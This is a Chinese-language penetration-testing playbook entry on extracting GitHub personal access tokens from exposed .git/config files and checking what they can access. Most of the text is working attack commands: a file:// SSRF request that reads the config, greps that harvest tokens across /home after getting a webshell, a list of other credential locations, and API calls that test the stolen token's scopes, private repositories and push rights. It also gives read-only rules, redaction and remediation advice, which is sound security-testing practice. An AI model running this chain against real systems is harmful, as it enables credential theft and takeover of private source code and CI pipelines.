# .git/config 内嵌 GitHub PAT → 全权限私有仓库接管（只读验证链）

> 归类：info-leak（凭据泄露；下游影响为源码/CI 供应链接管）
> 典型成因：部署脚本 `git clone https://oauth2:<PAT>@github.com/<owner>/<repo>.git`，凭据被固化进 `remote.origin.url`；站点目录被打包/备份/暴露，或存在任意文件读取时即泄露。

## 1. 前置

- 能读取目标绝对路径（任一通道即可）：未授权 `file://` SSRF、LFI、调试接口、`.git/` 目录暴露、备份包；或本机低权命令执行（php eval 驻留脚本、webshell、Web 进程 uid）。
- 出网可访问 `api.github.com`（本机有系统代理时按需 `--noproxy '*'`）。

## 2. 取 token

```bash
# 经目标侧任意文件读取拿 .git/config（示例用未授权 file:// 调试接口）
curl -g -sS --noproxy '*' \
  "http://<HOST>/Demo/curlPost?url=file:///<APP_ROOT>/.git/config&header[]=X-Test:%20a&data=abc" \
  -o gitconfig.txt
grep -nE 'oauth2:|x-access-token|ghp_|github_pat_' gitconfig.txt
```

已有本机命令执行时，先一次扫全站（同一 token 常在多个兄弟应用目录重复落盘）：

```bash
grep -h url /home/*/.git/config 2>/dev/null
ls -l /home/*/.git/config
```

命中形态：

```ini
[remote "origin"]
	url = https://oauth2:<REDACTED>@github.com/<owner>/<repo>.git
```

同类落点（`.git/config` 没有时按序找）：

- `~/.git-credentials`（`https://user:token@github.com`）
- `~/.netrc` / `_netrc`
- 项目 `.env`、CI 配置（`.github/workflows/*.yml`）、`docker-compose.yml`
- `.git/objects` 历史里的旧 URL（`git log -p` 可取，但需仓库可打包）

## 3. 判类型

| 前缀 | 类型 | 含义 |
|---|---|---|
| `ghp_` | classic PAT | scope 由创建时勾选，常见全量（repo/admin:org/workflow/delete_repo） |
| `github_pat_` | fine-grained PAT | 按仓库+权限收敛，需 `/user/installations` 看安装范围 |
| `gho_`/`ghu_`/`ghs_` | OAuth/用户/服务 token | 分别对应 OAuth App、GitHub App 用户、App 安装 token |

## 4. 只读验证（三步，全部 GET）

```bash
export GH='<REDACTED>'
UA='Accept: application/vnd.github+json'

# ① 身份 + scope（响应头 x-oauth-scopes 就是权限清单）
curl -sS -D hdr.txt -o me.json -H "Authorization: token $GH" -H "$UA" https://api.github.com/user
head -20 hdr.txt; cat me.json
# 期望 HTTP/2 200，body.login 非空；x-oauth-scopes: admin:enterprise, admin:org, repo, workflow, delete_repo, ...

# ② 仓库面：数量 + 是否私有 + 是否有写权限
curl -sS -H "Authorization: token $GH" -H "$UA" \
  'https://api.github.com/user/repos?per_page=100&sort=updated' \
  | jq '{count:length, private:([.[]|select(.private)]|length), push:([.[]|select(.permissions.push)]|length)}'
# 本例：count=93 / private=93 / push=93

# ③ 组织面
curl -sS -H "Authorization: token $GH" -H "$UA" https://api.github.com/user/orgs
# 期望 [{"login":"<org>", ...}]
```

补充（不改状态）：

```bash
curl -sS -H "Authorization: token $GH" -H "$UA" https://api.github.com/rate_limit
curl -sS -H "Authorization: token $GH" -H "$UA" https://api.github.com/user/installations   # fine-grained 看仓库范围
```

## 5. 判据

1. `GET /user` → `200`，`login` 与来源账号一致；
2. `x-oauth-scopes` 含 `repo`（+ `workflow`/`admin:org`/`delete_repo` 表明更严重）；
3. `/user/repos` 返回的私有仓库数 > 0，且 `permissions.push=true`（写权限，不只是读）；
4. `/user/orgs` 非空或 `/orgs/<org>/repos` 返回私有仓库 → 组织级影响。

四项同时成立 = 「全权限 PAT，可读写私有源码与 CI」。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `401 Bad credentials` | token 已轮换/撤销，或从响应里抄漏字符；重新从目标读原始 config |
| `403 organization requires SSO` | 组织启用 SAML SSO，PAT 需网页授权；记录该组织名即可，别硬闯 |
| `200` 但 `x-oauth-scopes` 为空 | fine-grained token → 查 `/user/installations` 与 `/repos/<o>/<r>` 的 permissions |
| `.git/config` 里是 `git@github.com:` / `credential.helper` | 无明文 token → 转 `~/.git-credentials`、`~/.netrc`、CI secrets、`.git/objects` |
| 目标侧读文件返回 404/空 | 路径不对：应用根可能在 `/home/<app>`、`/www/wwwroot/<domain>`；先读 nginx vhost 定位 docroot |

## 7. 边界与处置

- **全程只读**：只做 `GET /user`、`/user/repos`、`/user/orgs`、`/rate_limit`；不 push、不改分支、不删仓库、不触发 workflow。
- 拉取源码前先与授权方确认；拿到后重点看 `.github/workflows/*`、部署脚本、云厂商 AK/SK（PAT → 源码 → 云凭据是常见接力）。
- 入库/汇报一律 `ghp_****<REDACTED>`，不写明文；实测到即报备轮换（撤销旧 PAT、改用 deploy key 或 GitHub App、克隆时用 credential.helper 避免写入 .git/config）。
- 影响面按「私有仓库数 + 是否有 push + 是否组织级 + workflow 权限」四维描述，不要用「可能」夸大。

## 8. 同模板多落点与文件权限（实测补充）

- 同一目标上 `/home/mm_stat/.git/config` 与 `/home/simpleapi/.git/config` 两处**独立**文件出现**同一**明文 PAT（同一部署模板批量 clone 的典型形态）。只查一个应用目录会漏掉兄弟目录——务必 `grep -h url /home/*/.git/config`。
- 两文件均为 `-rw-r--r-- root root`（644，全局可读）：本机任何用户（含 Web 进程 nginx uid=1000）直接 `cat` 即可，不依赖该应用自身的文件读取漏洞。
- 拿到低权命令执行（php eval 驻留脚本 / webshell）后的收割顺序：
  1. `grep -rIl -e 'ghp_' -e 'oauth2:' /home/*/.git/config 2>/dev/null` 找 token 文件；
  2. `grep -h '^[[:space:]]*url' /home/*/.git/config` 取全部 remote URL；
  3. 判同一 token 复用几个目录 → 影响面按「所有使用该模板的应用及其对应私有仓库」计算。
- 同目录 `.env` 常同时含 MySQL/Redis 明文口令，一并核对（本环境已另条入库）。
- 判据：多目录重复出现同一 `ghp_` + 文件 644 + 低权用户可读 → 定级 high/critical，无需再证明可利用性。